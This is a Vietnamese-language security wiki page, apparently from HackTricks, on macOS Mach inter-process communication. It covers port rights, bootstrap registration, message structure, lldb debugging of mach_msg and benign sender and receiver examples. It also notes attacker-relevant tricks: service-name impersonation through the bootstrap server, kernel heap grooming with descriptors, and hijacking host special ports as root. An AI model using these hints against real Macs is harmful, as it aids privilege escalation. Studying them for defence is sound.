# <span class="translation-source-anchor" id="macos-ipc---inter-process-communication"></span>macOS IPC - Giao tiếp giữa các tiến trình

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="mach-messaging-via-ports"></span>Nhắn tin Mach qua các cổng

### <span class="translation-source-anchor" id="basic-information"></span>Thông tin cơ bản

Mach sử dụng **tác vụ** làm **đơn vị nhỏ nhất** để chia sẻ tài nguyên, và mỗi tác vụ có thể chứa **nhiều luồng**. Các **tác vụ và luồng này được ánh xạ 1:1 tương ứng với các tiến trình và luồng POSIX**.

Giao tiếp giữa các tác vụ diễn ra thông qua Giao tiếp liên tiến trình Mach (IPC), sử dụng các kênh liên lạc một chiều. **Tin nhắn được truyền giữa các cổng**, hoạt động gần giống như **hàng đợi tin nhắn** do kernel quản lý.

Một **cổng** là thành phần **cơ bản** của Mach IPC. Nó có thể được dùng để **gửi và nhận** tin nhắn.

Mỗi tiến trình có một **bảng IPC**, trong đó có thể tìm thấy **các cổng Mach của tiến trình**. Tên của một cổng Mach thực chất là một con số (con trỏ đến đối tượng kernel).

Một tiến trình cũng có thể gửi tên cổng cùng một số quyền **đến một tác vụ khác** , và kernel sẽ làm cho mục này xuất hiện trong **bảng IPC của tác vụ kia** .

### <span class="translation-source-anchor" id="port-rights"></span>Quyền đối với cổng

Quyền đối với cổng, xác định những thao tác mà một tác vụ có thể thực hiện, đóng vai trò then chốt trong giao tiếp này. Các **quyền đối với cổng** có thể có gồm ([định nghĩa tại đây](https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html)):<sup>[[1]](#references)</sup>

- **Quyền nhận**, cho phép nhận tin nhắn được gửi đến cổng. Các cổng Mach là hàng đợi MPSC (nhiều bên gửi, một bên nhận), nghĩa là trong toàn hệ thống chỉ có thể có **một quyền nhận cho mỗi cổng** (khác với pipe, nơi nhiều tiến trình đều có thể giữ bộ mô tả tệp ở đầu đọc của cùng một pipe).
  - Một **tác vụ có quyền Nhận** có thể nhận tin nhắn và **tạo quyền Gửi**, cho phép tác vụ gửi tin nhắn. Ban đầu, chỉ **tác vụ sở hữu mới có quyền Nhận đối với cổng**.
  - Nếu chủ sở hữu quyền Nhận **chết** hoặc bị giết, **quyền gửi sẽ trở nên vô dụng (tên chết).**
- **Quyền Gửi**, cho phép gửi tin nhắn đến cổng.
  - Quyền Gửi có thể được **nhân bản** , vì vậy tác vụ sở hữu quyền Gửi có thể nhân bản quyền này và **cấp quyền đó cho tác vụ thứ ba**.
  - Lưu ý rằng **quyền đối với cổng** cũng có thể được **chuyển** qua các tin nhắn Mach.
- **Quyền Gửi một lần**, cho phép gửi một tin nhắn đến cổng rồi biến mất.
  - Quyền này **không thể** được **nhân bản**, nhưng có thể được **di chuyển**.
- **Quyền tập hợp cổng**, chỉ định một _tập hợp cổng_ thay vì một cổng đơn lẻ. Lấy tin nhắn khỏi một tập hợp cổng sẽ lấy tin nhắn từ một trong các cổng thuộc tập hợp đó. Có thể dùng tập hợp cổng để lắng nghe đồng thời trên nhiều cổng, tương tự như `select`/`poll`/`epoll`/`kqueue` trong Unix.
- **Tên chết** không phải là một quyền cổng thực sự mà chỉ là một chỗ giữ chỗ. Khi một cổng bị hủy, mọi quyền cổng hiện có đối với cổng đó đều trở thành tên chết.

**Các tác vụ có thể chuyển quyền SEND cho tác vụ khác**, cho phép chúng gửi tin nhắn phản hồi. **Quyền SEND cũng có thể được nhân bản, vì vậy một tác vụ có thể sao chép quyền đó và cấp cho tác vụ thứ ba**. Điều này, kết hợp với một tiến trình trung gian gọi là **máy chủ bootstrap**, cho phép các tác vụ giao tiếp hiệu quả với nhau.

### <span class="translation-source-anchor" id="file-ports"></span>Cổng tệp

Cổng tệp cho phép đóng gói bộ mô tả tệp trong các cổng Mach (bằng quyền cổng Mach). Có thể tạo một `fileport` từ một bộ mô tả tệp cho trước bằng `fileport_makeport` và tạo một bộ mô tả tệp từ một `fileport` bằng `fileport_makefd`.

### <span class="translation-source-anchor" id="establishing-a-communication"></span>Thiết lập giao tiếp

Như đã đề cập trước đó, có thể gửi các quyền bằng thông điệp Mach; tuy nhiên, bạn **không thể gửi một quyền nếu chưa có sẵn một quyền** để gửi thông điệp Mach. Vậy, giao tiếp đầu tiên được thiết lập như thế nào?

Trong trường hợp này, **máy chủ bootstrap** (**launchd** trên macOS) có vai trò quan trọng; vì **mọi người đều có thể nhận quyền SEND tới máy chủ bootstrap**, nên ta có thể yêu cầu máy chủ cấp quyền gửi thông điệp đến một tiến trình khác:

1. Tác vụ **A** tạo một **cổng mới** và nhận **quyền RECEIVE** trên cổng đó.
2. Tác vụ **A**, với tư cách là bên nắm giữ quyền RECEIVE, **tạo quyền SEND cho cổng**.
3. Tác vụ **A** thiết lập **kết nối** với **máy chủ bootstrap** và **gửi cho máy chủ quyền SEND** của cổng mà nó đã tạo lúc đầu.
   - Hãy nhớ rằng bất kỳ ai cũng có thể nhận quyền SEND tới máy chủ bootstrap.
4. Tác vụ A gửi thông điệp `bootstrap_register` đến máy chủ bootstrap để **liên kết cổng được chỉ định với một tên** như `com.apple.taska`
5. Tác vụ **B** tương tác với **máy chủ bootstrap** để thực hiện thao tác bootstrap **tra cứu tên dịch vụ** (`bootstrap_lookup`). Để máy chủ bootstrap có thể phản hồi, tác vụ B sẽ gửi cho máy chủ một **quyền SEND tới một cổng mà tác vụ đã tạo trước đó** trong thông điệp tra cứu. Nếu tra cứu thành công, **máy chủ sẽ sao chép quyền SEND** nhận được từ Tác vụ A rồi **chuyển quyền đó cho Tác vụ B**.
   - Hãy nhớ rằng bất kỳ ai cũng có thể nhận quyền SEND tới máy chủ bootstrap.
6. Với quyền SEND này, **Tác vụ B** có thể **gửi** một **thông điệp** **đến Tác vụ A**.
7. Để giao tiếp hai chiều, thông thường tác vụ **B** tạo một cổng mới có quyền **RECEIVE** và quyền **SEND** , rồi cấp **quyền SEND cho Tác vụ A** để tác vụ này có thể gửi thông điệp đến Tác vụ B (giao tiếp hai chiều).

Máy chủ bootstrap **không thể xác thực** tên dịch vụ mà một tác vụ tự nhận. Điều này có nghĩa là một **tác vụ** có thể **mạo danh bất kỳ tác vụ hệ thống nào**, chẳng hạn như giả mạo **tên dịch vụ ủy quyền** rồi chấp thuận mọi yêu cầu.

Sau đó, Apple lưu **tên các dịch vụ do hệ thống cung cấp** trong các tệp cấu hình bảo mật, nằm trong các thư mục được **SIP bảo vệ** : `/System/Library/LaunchDaemons` và `/System/Library/LaunchAgents`. Cùng với mỗi tên dịch vụ, **tệp nhị phân tương ứng cũng được lưu trữ**. Máy chủ bootstrap sẽ tạo và nắm giữ **quyền RECEIVE cho mỗi tên dịch vụ này**.

Đối với các dịch vụ được xác định trước này, **quy trình tra cứu có đôi chút khác biệt**. Khi có yêu cầu tra cứu tên dịch vụ, launchd sẽ khởi chạy dịch vụ theo cách động. Quy trình mới như sau:

- Tác vụ **B** bắt đầu thao tác bootstrap **tra cứu** tên dịch vụ.
- **launchd** kiểm tra xem tác vụ có đang chạy hay không; nếu chưa, nó sẽ **khởi chạy** tác vụ.
- Tác vụ **A** (dịch vụ) thực hiện thao tác **đăng ký với bootstrap** (`bootstrap_check_in()`). Tại đây, máy chủ **bootstrap** tạo một quyền SEND, giữ quyền đó và **chuyển quyền RECEIVE cho Tác vụ A**.
- launchd sao chép **quyền SEND rồi gửi cho Tác vụ B**.
- Tác vụ **B** tạo một cổng mới có quyền **RECEIVE** và quyền **SEND** , rồi cấp **quyền SEND cho Tác vụ A** (svc) để tác vụ này có thể gửi thông điệp đến TÁC VỤ B (giao tiếp hai chiều).

Tuy nhiên, quy trình này chỉ áp dụng cho các tác vụ hệ thống được xác định trước. Các tác vụ không thuộc hệ thống vẫn hoạt động như mô tả ban đầu, điều này có thể tạo điều kiện cho việc giả mạo danh tính.

> [!CAUTION]
> Vì vậy, launchd tuyệt đối không được gặp sự cố, nếu không toàn bộ hệ thống sẽ gặp sự cố.

### <span class="translation-source-anchor" id="a-mach-message"></span>Một thông điệp Mach

[Tìm hiểu thêm tại đây](https://sector7.computest.nl/post/2023-10-xpc-audit-token-spoofing/)<sup>[[4]](#references)</sup>

Hàm `mach_msg`, về cơ bản là một lời gọi hệ thống, được dùng để gửi và nhận thông điệp Mach. Hàm này yêu cầu thông điệp cần gửi làm đối số đầu tiên. Thông điệp phải bắt đầu bằng cấu trúc `mach_msg_header_t`, theo sau là nội dung thông điệp thực tế. Cấu trúc này được định nghĩa như sau:

```c
typedef struct {
	mach_msg_bits_t               msgh_bits;
	mach_msg_size_t               msgh_size;
	mach_port_t                   msgh_remote_port;
	mach_port_t                   msgh_local_port;
	mach_port_name_t              msgh_voucher_port;
	mach_msg_id_t                 msgh_id;
} mach_msg_header_t;
```

Các tiến trình có _**quyền nhận**_ có thể nhận thông điệp trên một cổng Mach. Ngược lại, **bên gửi** được cấp quyền _**gửi**_ hoặc _**gửi một lần**_. Quyền gửi một lần chỉ dùng để gửi một thông điệp duy nhất, sau đó quyền này sẽ mất hiệu lực.<sup>[[11]](#references)</sup>

Trường đầu tiên **`msgh_bits`** là một bitmap:

- Bit đầu tiên (có trọng số cao nhất) được dùng để cho biết thông điệp là phức hợp (sẽ nói thêm bên dưới)
- Bit thứ 3 và thứ 4 được kernel sử dụng
- **5 bit có trọng số thấp nhất của byte thứ 2** có thể được dùng cho **voucher**: một loại cổng khác để gửi các cặp khóa/giá trị.
- **5 bit có trọng số thấp nhất của byte thứ 3** có thể được dùng cho **cổng cục bộ**
- **5 bit có trọng số thấp nhất của byte thứ 4** có thể được dùng cho **cổng từ xa**

Các kiểu có thể chỉ định trong voucher, cổng cục bộ và cổng từ xa gồm ([**mach/message.h**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html)):<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_TYPE_MOVE_RECEIVE      16      /* Must hold receive right */
#define MACH_MSG_TYPE_MOVE_SEND         17      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MOVE_SEND_ONCE    18      /* Must hold sendonce right */
#define MACH_MSG_TYPE_COPY_SEND         19      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MAKE_SEND         20      /* Must hold receive right */
#define MACH_MSG_TYPE_MAKE_SEND_ONCE    21      /* Must hold receive right */
#define MACH_MSG_TYPE_COPY_RECEIVE      22      /* NOT VALID */
#define MACH_MSG_TYPE_DISPOSE_RECEIVE   24      /* must hold receive right */
#define MACH_MSG_TYPE_DISPOSE_SEND      25      /* must hold send right(s) */
#define MACH_MSG_TYPE_DISPOSE_SEND_ONCE 26      /* must hold sendonce right */
```

Ví dụ, có thể dùng `MACH_MSG_TYPE_MAKE_SEND_ONCE` để **cho biết** cần tạo và chuyển giao **quyền** **gửi một lần** cho cổng này. Cũng có thể chỉ định `MACH_PORT_NULL` để ngăn bên nhận trả lời.

Để dễ dàng **giao tiếp hai chiều** , một tiến trình có thể chỉ định một **cổng Mach** trong **tiêu đề thông điệp** Mach, gọi là _cổng trả lời_ (**`msgh_local_port`**), nơi **bên nhận** thông điệp có thể **gửi câu trả lời** cho thông điệp này.

> [!TIP]
> Lưu ý rằng kiểu giao tiếp hai chiều này được dùng trong các thông điệp XPC cần phản hồi (`xpc_connection_send_message_with_reply` và `xpc_connection_send_message_with_reply_sync`). Tuy nhiên, như đã giải thích trước đó, **thường người ta tạo các cổng khác nhau** để thiết lập giao tiếp hai chiều.

Các trường còn lại của tiêu đề thông điệp là:

- `msgh_size`: kích thước của toàn bộ gói tin.
- `msgh_remote_port`: cổng dùng để gửi thông điệp này.
- `msgh_voucher_port`: [voucher Mach](https://robert.sesek.com/2023/6/mach_vouchers.html).
- `msgh_id`: ID của thông điệp này, được bên nhận diễn giải.

> [!CAUTION]
> Lưu ý rằng **các thông điệp mach được gửi qua một `mach port`**, là một kênh liên lạc **một bên nhận**, **nhiều bên gửi** được tích hợp trong nhân mach. **Nhiều tiến trình** có thể **gửi thông điệp** đến một mach port, nhưng tại bất kỳ thời điểm nào, chỉ **một tiến trình duy nhất có thể đọc** từ đó.

Thông điệp được tạo thành từ phần đầu **`mach_msg_header_t`** , theo sau là **phần thân** và **phần đuôi** (nếu có), đồng thời có thể cấp quyền trả lời thông điệp đó. Trong những trường hợp này, nhân chỉ cần chuyển thông điệp từ tác vụ này sang tác vụ khác.

**Phần đuôi** là **thông tin được nhân thêm vào thông điệp** (người dùng không thể thiết lập), có thể được yêu cầu khi nhận thông điệp bằng các cờ `MACH_RCV_TRAILER_<trailer_opt>` (có thể yêu cầu nhiều loại thông tin khác nhau).

#### <span class="translation-source-anchor" id="complex-messages"></span>Thông điệp phức hợp

Tuy nhiên, còn có những thông điệp **phức hợp** hơn, chẳng hạn như các thông điệp truyền thêm quyền cổng hoặc chia sẻ bộ nhớ, trong đó nhân cũng cần gửi các đối tượng này đến bên nhận. Trong những trường hợp này, bit có trọng số cao nhất của phần đầu `msgh_bits` được đặt.

Các bộ mô tả có thể truyền được định nghĩa trong [**`mach/message.h`**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html):<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_PORT_DESCRIPTOR                0
#define MACH_MSG_OOL_DESCRIPTOR                 1
#define MACH_MSG_OOL_PORTS_DESCRIPTOR           2
#define MACH_MSG_OOL_VOLATILE_DESCRIPTOR        3
#define MACH_MSG_GUARDED_PORT_DESCRIPTOR        4

#pragma pack(push, 4)

typedef struct{
	natural_t                     pad1;
	mach_msg_size_t               pad2;
	unsigned int                  pad3 : 24;
	mach_msg_descriptor_type_t    type : 8;
} mach_msg_type_descriptor_t;
```

Ở chế độ 32 bit, tất cả các bộ mô tả đều có kích thước 12B và kiểu bộ mô tả nằm ở byte thứ 11. Ở chế độ 64 bit, kích thước thay đổi.

> [!CAUTION]
> Nhân sẽ sao chép các bộ mô tả từ tác vụ này sang tác vụ khác, nhưng trước tiên **tạo một bản sao trong bộ nhớ nhân**. Kỹ thuật này, được gọi là “Phong Thủy” (Feng Shui), đã bị lạm dụng trong một số vụ khai thác để khiến **nhân sao chép dữ liệu vào bộ nhớ của nó** bằng cách buộc một tiến trình gửi bộ mô tả cho chính nó. Sau đó, tiến trình có thể nhận các thông điệp (nhân sẽ giải phóng chúng).
>
> Cũng có thể **gửi quyền cổng đến một tiến trình dễ bị tổn thương**; khi đó, các quyền cổng sẽ xuất hiện trong tiến trình (ngay cả khi tiến trình đó không xử lý chúng).

### <span class="translation-source-anchor" id="mac-ports-apis"></span>API cổng Mac

Lưu ý rằng các cổng được liên kết với không gian tên của tác vụ, vì vậy khi tạo hoặc tìm kiếm một cổng, không gian tên của tác vụ cũng được truy vấn (xem thêm trong `mach/mach_port.h`):<sup>[[6]](#references)</sup>

- **`mach_port_allocate` | `mach_port_construct`**: **Tạo** một cổng.
  - `mach_port_allocate` cũng có thể tạo một **tập hợp cổng**: quyền nhận trên một nhóm cổng. Khi nhận được thông điệp, cổng mà thông điệp đến từ đó sẽ được chỉ rõ.
- `mach_port_allocate_name`: Thay đổi tên cổng (mặc định là số nguyên 32 bit)
- `mach_port_names`: Lấy tên các cổng từ một mục tiêu
- `mach_port_type`: Lấy các quyền của một tác vụ đối với một tên
- `mach_port_rename`: Đổi tên một cổng (tương tự dup2 đối với FD)
- `mach_port_allocate`: Cấp phát một RECEIVE, PORT_SET hoặc DEAD_NAME mới
- `mach_port_insert_right`: Tạo một quyền mới trên một cổng mà bạn có quyền RECEIVE
- `mach_port_...`
- **`mach_msg`** | **`mach_msg_overwrite`**: Các hàm dùng để **gửi và nhận thông điệp mach**. Phiên bản overwrite cho phép chỉ định một bộ đệm khác để nhận thông điệp (phiên bản còn lại sẽ dùng lại bộ đệm đó).

### <span class="translation-source-anchor" id="debug-mach_msg"></span>Gỡ lỗi mach_msg

Vì các hàm **`mach_msg`** và **`mach_msg_overwrite`** được dùng để gửi và nhận thông điệp, đặt điểm dừng tại chúng sẽ cho phép kiểm tra các thông điệp đã gửi và nhận.

Ví dụ, hãy bắt đầu gỡ lỗi bất kỳ ứng dụng nào bạn có thể gỡ lỗi, vì ứng dụng sẽ tải **`libSystem.B` sử dụng hàm này**.

<pre class="language-armasm"><code class="lang-armasm"><strong>(lldb) b mach_msg
</strong>Breakpoint 1: where = libsystem_kernel.dylib`mach_msg, address = 0x00000001803f6c20
<strong>(lldb) r
</strong>Process 71019 launched: '/Users/carlospolop/Desktop/sandboxedapp/SandboxedShellAppDown.app/Contents/MacOS/SandboxedShellApp' (arm64)
Process 71019 stopped
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
    frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
libsystem_kernel.dylib`mach_msg:
->  0x181d3ac20 <+0>:  pacibsp
    0x181d3ac24 <+4>:  sub    sp, sp, #0x20
    0x181d3ac28 <+8>:  stp    x29, x30, [sp, #0x10]
    0x181d3ac2c <+12>: add    x29, sp, #0x10
Target 0: (SandboxedShellApp) stopped.
<strong>(lldb) bt
</strong>* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
  * frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
    frame #1: 0x0000000181ac3454 libxpc.dylib`_xpc_pipe_mach_msg + 56
    frame #2: 0x0000000181ac2c8c libxpc.dylib`_xpc_pipe_routine + 388
    frame #3: 0x0000000181a9a710 libxpc.dylib`_xpc_interface_routine + 208
    frame #4: 0x0000000181abbe24 libxpc.dylib`_xpc_init_pid_domain + 348
    frame #5: 0x0000000181abb398 libxpc.dylib`_xpc_uncork_pid_domain_locked + 76
    frame #6: 0x0000000181abbbfc libxpc.dylib`_xpc_early_init + 92
    frame #7: 0x0000000181a9583c libxpc.dylib`_libxpc_initializer + 1104
    frame #8: 0x000000018e59e6ac libSystem.B.dylib`libSystem_initializer + 236
    frame #9: 0x0000000181a1d5c8 dyld`invocation function for block in dyld4::Loader::findAndRunAllInitializers(dyld4::RuntimeState&) const::$_0::operator()() const + 168
</code></pre>

Để lấy các đối số của **`mach_msg`** , hãy kiểm tra các thanh ghi. Đây là các đối số (từ [mach/message.h](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html)):

```c
__WATCHOS_PROHIBITED __TVOS_PROHIBITED
extern mach_msg_return_t        mach_msg(
	mach_msg_header_t *msg,
	mach_msg_option_t option,
	mach_msg_size_t send_size,
	mach_msg_size_t rcv_size,
	mach_port_name_t rcv_name,
	mach_msg_timeout_t timeout,
	mach_port_name_t notify);
```

Lấy các giá trị từ các thanh ghi:

```armasm
reg read $x0 $x1 $x2 $x3 $x4 $x5 $x6
      x0 = 0x0000000124e04ce8 ;mach_msg_header_t (*msg)
      x1 = 0x0000000003114207 ;mach_msg_option_t (option)
      x2 = 0x0000000000000388 ;mach_msg_size_t (send_size)
      x3 = 0x0000000000000388 ;mach_msg_size_t (rcv_size)
      x4 = 0x0000000000001f03 ;mach_port_name_t (rcv_name)
      x5 = 0x0000000000000000 ;mach_msg_timeout_t (timeout)
      x6 = 0x0000000000000000 ;mach_port_name_t (notify)
```

Kiểm tra tiêu đề thông điệp bằng cách xem đối số đầu tiên:

```armasm
(lldb) x/6w $x0
0x124e04ce8: 0x00131513 0x00000388 0x00000807 0x00001f03
0x124e04cf8: 0x00000b07 0x40000322

; 0x00131513 -> mach_msg_bits_t (msgh_bits) = 0x13 (MACH_MSG_TYPE_COPY_SEND) in local | 0x1500 (MACH_MSG_TYPE_MAKE_SEND_ONCE) in remote | 0x130000 (MACH_MSG_TYPE_COPY_SEND) in voucher
; 0x00000388 -> mach_msg_size_t (msgh_size)
; 0x00000807 -> mach_port_t (msgh_remote_port)
; 0x00001f03 -> mach_port_t (msgh_local_port)
; 0x00000b07 -> mach_port_name_t (msgh_voucher_port)
; 0x40000322 -> mach_msg_id_t (msgh_id)
```

Kiểu `mach_msg_bits_t` đó rất phổ biến để cho phép phản hồi.

### <span class="translation-source-anchor" id="enumerate-ports"></span>Liệt kê các cổng

```bash
lsmp -p <pid>

sudo lsmp -p 1
Process (1) : launchd
  name      ipc-object    rights     flags   boost  reqs  recv  send sonce oref  qlimit  msgcount  context            identifier  type
---------   ----------  ----------  -------- -----  ---- ----- ----- ----- ----  ------  --------  ------------------ ----------- ------------
0x00000203  0x181c4e1d  send        --------        ---            2                                                  0x00000000  TASK-CONTROL SELF (1) launchd
0x00000303  0x183f1f8d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x00000403  0x183eb9dd  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000051b  0x1840cf3d  send        --------        ---            2        ->        6         0  0x0000000000000000 0x00011817  (380) WindowServer
0x00000603  0x183f698d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000070b  0x175915fd  recv,send   ---GS---     0  ---      1     2         Y        5         0  0x0000000000000000
0x00000803  0x1758794d  send        --------        ---            1                                                  0x00000000  CLOCK
0x0000091b  0x192c71fd  send        --------        D--            1        ->        1         0  0x0000000000000000 0x00028da7  (418) runningboardd
0x00000a6b  0x1d4a18cd  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00006a03  (92247) Dock
0x00000b03  0x175a5d4d  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00001803  (310) logd
[...]
0x000016a7  0x192c743d  recv,send   --TGSI--     0  ---      1     1         Y       16         0  0x0000000000000000
                  +     send        --------        ---            1         <-                                       0x00002d03  (81948) seserviced
                  +     send        --------        ---            1         <-                                       0x00002603  (74295) passd
                  [...]
```

**name** là tên mặc định được cấp cho cổng (hãy xem nó **tăng dần** trong 3 byte đầu tiên). **`ipc-object`** là **mã định danh** duy nhất đã được **làm rối** của cổng.\
Cũng lưu ý rằng các cổng chỉ có quyền **`send`** dùng để **xác định chủ sở hữu** của nó (tên cổng + PID).\
Cũng lưu ý việc dùng **`+`** để biểu thị **các tác vụ khác được kết nối với cùng một cổng**.

Bạn cũng có thể dùng [**procesxp**](https://www.newosxbook.com/tools/procexp.html) để xem cả **tên dịch vụ đã đăng ký** (khi SIP bị tắt do cần `com.apple.system-task-port`):

```
procesp 1 ports
```

Bạn có thể cài đặt công cụ này trên iOS bằng cách tải xuống từ [http://newosxbook.com/tools/binpack64-256.tar.gz](http://newosxbook.com/tools/binpack64-256.tar.gz)

### <span class="translation-source-anchor" id="code-example"></span>Ví dụ mã

Lưu ý cách **bên gửi** **cấp phát** một cổng, tạo **quyền gửi** cho tên `org.darlinghq.example` và gửi nó đến **máy chủ bootstrap** , trong khi bên gửi yêu cầu **quyền gửi** của tên đó và sử dụng nó để **gửi thông điệp**.<sup>[[1]](#references)</sup>

{{#tabs}}
{{#tab name="receiver.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc receiver.c -o receiver

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Create a new port.
    mach_port_t port;
    kern_return_t kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &port);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_allocate() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_allocate() created port right name %d\n", port);


    // Give us a send right to this port, in addition to the receive right.
    kr = mach_port_insert_right(mach_task_self(), port, port, MACH_MSG_TYPE_MAKE_SEND);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_insert_right() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_insert_right() inserted a send right\n");


    // Send the send right to the bootstrap server, so that it can be looked up by other processes.
    kr = bootstrap_register(bootstrap_port, "org.darlinghq.example", port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_register() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_register()'ed our port\n");


    // Wait for a message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
        mach_msg_trailer_t trailer;
    } message;

    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_RCV_MSG,     // Options. We're receiving a message.
        0,                // Size of the message being sent, if sending.
        sizeof(message),  // Size of the buffer for receiving.
        port,             // The port to receive a message on.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Got a message\n");

    message.some_text[9] = 0;
    printf("Text: %s, number: %d\n", message.some_text, message.some_number);
}
```

{{#endtab}}

{{#tab name="sender.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc sender.c -o sender

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Lookup the receiver port using the bootstrap server.
    mach_port_t port;
    kern_return_t kr = bootstrap_look_up(bootstrap_port, "org.darlinghq.example", &port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_look_up() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_look_up() returned port right name %d\n", port);


    // Construct our message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
    } message;

    message.header.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0);
    message.header.msgh_remote_port = port;
    message.header.msgh_local_port = MACH_PORT_NULL;

    strncpy(message.some_text, "Hello", sizeof(message.some_text));
    message.some_number = 35;

    // Send the message.
    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_SEND_MSG,    // Options. We're sending a message.
        sizeof(message),  // Size of the message being sent.
        0,                // Size of the buffer for receiving.
        MACH_PORT_NULL,   // A port to receive a message on, if receiving.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Sent a message\n");
}
```

{{#endtab}}
{{#endtabs}}

## <span class="translation-source-anchor" id="privileged-ports"></span>Các cổng đặc quyền

Một số cổng đặc biệt cho phép một tác vụ **thực hiện một số hành động nhạy cảm hoặc truy cập một số dữ liệu nhạy cảm** khi có quyền **SEND** đối với chúng. Các cổng này đáng chú ý từ góc độ của kẻ tấn công, vừa vì những khả năng của chúng, vừa vì khả năng **chia sẻ quyền SEND giữa các tác vụ**.

### <span class="translation-source-anchor" id="host-special-ports"></span>Các cổng đặc biệt của host

Các cổng này được biểu diễn bằng một số.

Có thể lấy quyền **SEND** bằng cách gọi **`host_get_special_port`** , còn quyền **RECEIVE** bằng cách gọi **`host_set_special_port`**. Tuy nhiên, cả hai lệnh gọi đều yêu cầu cổng **`host_priv`** , vốn chỉ có root mới truy cập được. Hơn nữa, trước đây root có thể gọi **`host_set_special_port`** và chiếm quyền điều khiển một cổng tùy ý, chẳng hạn như bỏ qua chữ ký mã bằng cách chiếm quyền điều khiển `HOST_KEXTD_PORT` (hiện nay SIP ngăn việc này).

Chúng được chia thành 2 nhóm: **7 cổng đầu tiên thuộc sở hữu của kernel** , gồm cổng 1 `HOST_PORT`, cổng 2 `HOST_PRIV_PORT`, cổng 3 `HOST_IO_MASTER_PORT` và cổng 7 `HOST_MAX_SPECIAL_KERNEL_PORT`.\
Các cổng bắt đầu **từ** số **8** thì **thuộc sở hữu của các daemon hệ thống** và có thể tìm thấy khai báo trong [**`host_special_ports.h`**](https://opensource.apple.com/source/xnu/xnu-4570.1.46/osfmk/mach/host_special_ports.h.auto.html).

- **Cổng Host**: Nếu một tiến trình có quyền **SEND** đối với cổng này, nó có thể lấy **thông tin** về **hệ thống** bằng cách gọi các hàm như:
  - `host_processor_info`: Lấy thông tin bộ xử lý
  - `host_info`: Lấy thông tin máy chủ
  - `host_virtual_physical_table_info`: Bảng trang ảo/vật lý (yêu cầu MACH_VMDEBUG)
  - `host_statistics`: Lấy thống kê máy chủ
  - `mach_memory_info`: Lấy bố cục bộ nhớ kernel
- **Cổng Host Priv**: Tiến trình có quyền **SEND** đối với cổng này có thể thực hiện các **hành động đặc quyền** như hiển thị dữ liệu khởi động hoặc thử tải phần mở rộng kernel. **Tiến trình phải là root** mới có được quyền này.
  - Ngoài ra, để gọi API **`kext_request`** , cần có các quyền entitlement khác **`com.apple.private.kext*`** , vốn chỉ được cấp cho các tệp nhị phân của Apple.
  - Các hàm khác có thể được gọi là:
    - `host_get_boot_info`: Get `machine_boot_info()`
    - `host_priv_statistics`: Lấy thống kê đặc quyền
    - `vm_allocate_cpm`: Cấp phát bộ nhớ vật lý liên tục
    - `host_processors`: Quyền gửi đến các bộ xử lý của máy chủ
    - `mach_vm_wire`: Đánh dấu bộ nhớ là thường trú
  - Vì **root** có thể truy cập quyền này, nên có thể gọi `host_set_[special/exception]_port[s]` để **chiếm quyền các cổng đặc biệt hoặc cổng ngoại lệ của máy chủ**.

Có thể **xem tất cả các cổng đặc biệt của máy chủ** bằng cách chạy:

```bash
procexp all ports | grep "HSP"
```

### <span class="translation-source-anchor" id="task-special-ports"></span>Các cổng đặc biệt của tác vụ

Đây là các cổng dành riêng cho những dịch vụ đã biết. Có thể lấy/đặt chúng bằng cách gọi `task_[get/set]_special_port`. Có thể tìm thấy chúng trong `task_special_ports.h`:

```c
typedef	int	task_special_port_t;

#define TASK_KERNEL_PORT	1	/* Represents task to the outside
					   world.*/
#define TASK_HOST_PORT		2	/* The host (priv) port for task.  */
#define TASK_BOOTSTRAP_PORT	4	/* Bootstrap environment for task. */
#define TASK_WIRED_LEDGER_PORT	5	/* Wired resource ledger for task. */
#define TASK_PAGED_LEDGER_PORT	6	/* Paged resource ledger for task. */
```

